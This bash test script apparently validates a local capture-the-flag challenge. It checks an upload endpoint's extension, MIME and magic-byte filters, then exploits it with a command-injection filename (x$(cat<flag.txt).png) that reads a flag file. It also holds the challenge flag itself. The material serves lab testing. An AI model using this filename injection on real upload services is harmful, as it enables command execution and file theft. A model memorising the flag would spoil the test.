#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8015
FLAG="OWL{upl04d_f1l3n4m3_cmdi_pwn3d_4rs3n4l_15e7a3}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-15-upload-arsenal ==="
docker compose up -d --build
for i in $(seq 1 40); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked on homepage"; exit 1; fi
# make minimal valid PNG
python3 -c "open('/tmp/owl15.png','wb').write(bytes.fromhex('89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de0000000c4944415478da6360000000020001e221bc330000000049454e44ae426082'))"
# layer checks: bad ext rejected
curl -s -F "file=@/tmp/owl15.png;type=image/png;filename=\"evil.php\"" $BASE/upload | grep -qi "not allowed" || { echo "FAIL ext check missing"; exit 1; }
# bad mime rejected
curl -s -F "file=@/tmp/owl15.png;type=text/plain;filename=\"x.png\"" $BASE/upload | grep -qi "content-type" || { echo "FAIL mime check missing"; exit 1; }
# bad magic rejected
echo "not an image" > /tmp/fake15.png
curl -s -F "file=@/tmp/fake15.png;type=image/png;filename=\"fake.png\"" $BASE/upload | grep -qi "magic" || { echo "FAIL magic check missing"; exit 1; }
echo "[+] 3 validation layers active"
# valid upload shows checksum
curl -s -F "file=@/tmp/owl15.png;type=image/png;filename=\"clean15.png\"" $BASE/upload | grep -qi "checksum" || { echo "FAIL checksum output missing"; exit 1; }
echo "[+] valid upload OK"
# command injection via filename → flag in checksum output (single quotes keep $() literal;
# no '/' allowed: basename() strips directories, so use relative path — app cwd is /app)
if ! curl -s -F 'file=@/tmp/owl15.png;type=image/png;filename="x$(cat<flag.txt).png"' $BASE/upload | grep -q "$FLAG"; then
  echo "FAIL flag via filename CMDi"; exit 1
fi
echo "[PASS] filename command injection → flag"
docker compose down
